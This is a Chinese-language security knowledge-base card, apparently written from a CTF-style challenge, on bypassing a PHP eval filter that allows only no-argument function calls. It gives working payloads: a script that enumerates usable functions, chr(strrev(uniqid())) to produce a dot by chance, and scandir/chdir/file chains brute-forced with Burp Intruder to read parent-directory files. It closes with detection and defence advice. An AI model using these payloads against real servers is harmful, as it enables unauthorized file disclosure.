---
id: web-php-rce-no-param-blacklist-fuzz-uniqid-dot-race
title: 无参数 RCE 的函数黑名单 fuzz：枚举内置函数找可用链，chr(strrev(uniqid())) 概率构造点号并条件竞争读文件
type: scenario
domain: web
path: web/php/rce
technique: php-no-param-blacklist-fuzz-uniqid-dot
tags:
- php
- rce
- no-parameter
- regex-bypass
- blacklist
- fuzz
- uniqid
- race-condition
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1247
  verified_at: '2026-12-14T11:56:06+08:00'
  notes: 已对照原文核对：无参正则与黑名单子串正则、get_defined_functions 枚举+正则反筛 fuzz、chr(strrev(uniqid())) 概率构造点号（本机 PHP 7.3.4 复测约 1/700）、scandir/next/chdir/end/file/implode 读链及 Burp Intruder 爆破截图均一致；未在目标环境复跑完整 payload；标题/别名/正文未含比赛名（tag ctf 为通用标签）。
url: /docs/web/php/rce/web-php-rce-no-param-blacklist-fuzz-uniqid-dot-race/
draft: false
kb_aliases:
- 无参数 RCE 黑名单 fuzz
- get_defined_functions 枚举可用函数
- uniqid 构造点号
- chr(strrev(uniqid())) 条件竞争
- 无参函数嵌套读上级文件
---

## 一句话结论

当 `eval` 前置正则只允许“无参函数嵌套调用”、且函数名黑名单过滤掉 readfile/localeconv/current/phpversion 等常规项时，先枚举 PHP 内置函数并用题目黑名单正则反筛出仍可用的无参函数，再用 `chr(strrev(uniqid()))` 概率生成点号 `.`（本机 PHP 7.3.4 实测约 1/700），配合 `scandir`/`next`/`chdir`/`end`/`file`/`implode` 组合与 Burp Intruder 重复爆破，直到多个随机点同时命中，即可列目录并读取上级目录文件。

## 原理

- **入口约束**：`';' === preg_replace('/[a-z]+\((?R)?\)/', NULL, $code)` 只匹配“小写字母函数名 + 空括号”，`(?R)` 允许递归嵌套；替换后只剩一个 `;` 才通过。因此只能使用无参函数，但可以任意嵌套，如 `echo(phpinfo());`。
- **黑名单是子串正则**：`readfile|if|time|local|sqrt|et|na|nt|strlen|info|path|rand|dec|bin|hex|oct|pi|exp|log` 会误杀大量函数名（含 `et`、`na`、`nt`、`if` 等子串），常规 `current(localeconv())`、`phpversion()` 数学链等都被堵住。与其逐个试，不如枚举全部内置函数反筛：用 `get_defined_functions()['internal']` 导出函数名，再用同一黑名单正则过滤，并排除含下划线的名字（下划线不在允许字符内），得到可用函数清单（如 `chdir`、`scandir`、`next`、`end`、`file`、`implode`、`chr`、`strrev`、`uniqid`）。
- **点号的概率构造**：`uniqid()` 返回 13 位十六进制串（秒+微秒）；`strrev()` 后末尾微秒部分的数字片段来到开头；PHP 把字符串转 int 时取开头的连续数字（如 `"235c..."` → 235），`chr()` 再对 256 取模，得到一个伪随机字节。当结果恰为 46 时就是 `.`。本机 PHP 7.3.4 实测 10 万次命中 143 次（约 1/700）。
- **读链**：`scandir('.')` 返回目录项数组（前两项为 `.`、`..`）；`next(scandir(...))` 取到 `..` 交给 `chdir()` 上跳；`end(scandir(...))` 取目录最后一项（如 `index.php`）；`file()` 读成行数组、`implode()` 拼接后 `echo` 输出。
- **为什么要爆破**：一次请求里每个 `chr(strrev(uniqid()))` 都独立随机，需要 k 个点同时命中时概率约为 (1/700)^k；用 Burp Intruder 高频重复请求（条件竞争式爆破），直到某次所有点恰好都是 `.`，即可成功读到文件。

## 触发条件

- 存在 `eval($_GET[...])` 一类入口，前置校验只允许无参函数调用链，并附带函数名子串黑名单。
- 目标 PHP 可调用 `uniqid`、`chr`、`strrev`、`scandir`、`chdir`、`file`、`implode`、`next`、`end` 等函数（未被 disable_functions 禁用）。
- 允许大量重复请求（无频率限制/封禁），用于概率爆破。

## 利用步骤

1. 枚举可用函数：本地导出 `get_defined_functions()['internal']`，用题目黑名单正则过滤并排除含 `_` 的名字，得到可用无参函数清单。
2. 验证点号生成：提交 `echo(chr(strrev(uniqid())));` 重复请求，观察输出中是否出现 `.`（概率约 1/700）。
3. 列当前目录（需爆破到点号命中）：`echo(implode(scandir(chr(strrev(uniqid())))));`。
4. 列上级目录：`echo(implode(scandir(next(scandir(chr(strrev(uniqid())))))));`（用 `next` 取 `..` 再 scandir）。
5. 上跳并读取上级目录中的文件：把 `chdir(next(scandir(chr(strrev(uniqid())))))` 嵌进外层 `uniqid()` 的参数里以节省语句，再用 `file(end(scandir(chr(strrev(uniqid())))))` 读目录最后一项，`implode` 拼接后输出。
6. 用 Burp Intruder 对同一请求重复爆破（原文数千次量级），直到所有随机点同时命中，响应中出现目标文件内容。

## PoC

```php
// 1) 枚举可用函数（本地执行）
$a = get_defined_functions()['internal'];
$f = fopen("function.txt", "w+");
foreach ($a as $key) { fputs($f, $key."\r\n"); }
fclose($f);
// Python 侧用题目黑名单正则过滤，排除含 '_' 的函数名
// re.findall(r'/readfile|if|time|local|sqrt|et|na|nt|strlen|info|path|rand|dec|bin|hex|oct|pi|exp|log/', name)
```

```php
// 2) 点号概率生成（重复请求，命中率约 1/700）
echo(chr(strrev(uniqid())));

// 3) 列目录 / 列上级目录
echo(implode(scandir(chr(strrev(uniqid())))));
echo(implode(scandir(next(scandir(chr(strrev(uniqid())))))));

// 4) 上跳并读上级目录文件（chdir 嵌在 uniqid 参数中，整体只有一条语句）
echo(implode(file(end(scandir(chr(strrev(uniqid(chdir(next(scandir(chr(strrev(uniqid())))))))))))));
```

原文最终 payload 需多次爆破才能让两个随机点同时命中；官方解法另有三角函数确定性构造点号的路子（见关联卡）。

## 变体与关联

- 点号的确定性/其他概率构造：`current(localeconv())`、`phpversion()` 三角函数链、`crypt`+`hebrevc` 概率链，分别见 [[web-php-rce-no-param-localeconv-scandir-chdir]]、[[web-php-rce-no-quote-dot-construction-phpversion-crypt]]。
- 外部数据入口：`get_defined_vars()`、请求头通道、`$_FILES` 通道等，见 [[web-php-rce-no-param-get-defined-vars]]、[[web-php-rce-no-param-header-channel-end-array-shift]]。
- 变体：黑名单不同时，fuzz 脚本只需替换正则；`uniqid` 被禁可换其他带随机/时间输出的无参函数（如 `microtime`、`time` 若未被禁）。
- 边界：命中概率低、需要大量请求；若目标有频率限制或 WAF 拦截重复请求，条件竞争难以完成；`chr(strrev(uniqid()))` 的输出分布与 PHP 版本/uniqid 实现相关，换环境需重新评估概率。

## 检测与防御

- 检测：eval 参数出现 `uniqid`、`strrev`、`chr`、`scandir`、`chdir`、`file`、`implode` 的组合链；同一参数在短时间内被大量重复请求（爆破特征）。
- 防御：不要 eval 用户输入；用 AST/函数白名单而非字符黑名单；`disable_functions` 覆盖 `uniqid`、`chr`、`scandir`、`chdir`、`file` 等构造链常用函数；`open_basedir` 限制目录；对高频重复请求做限速。
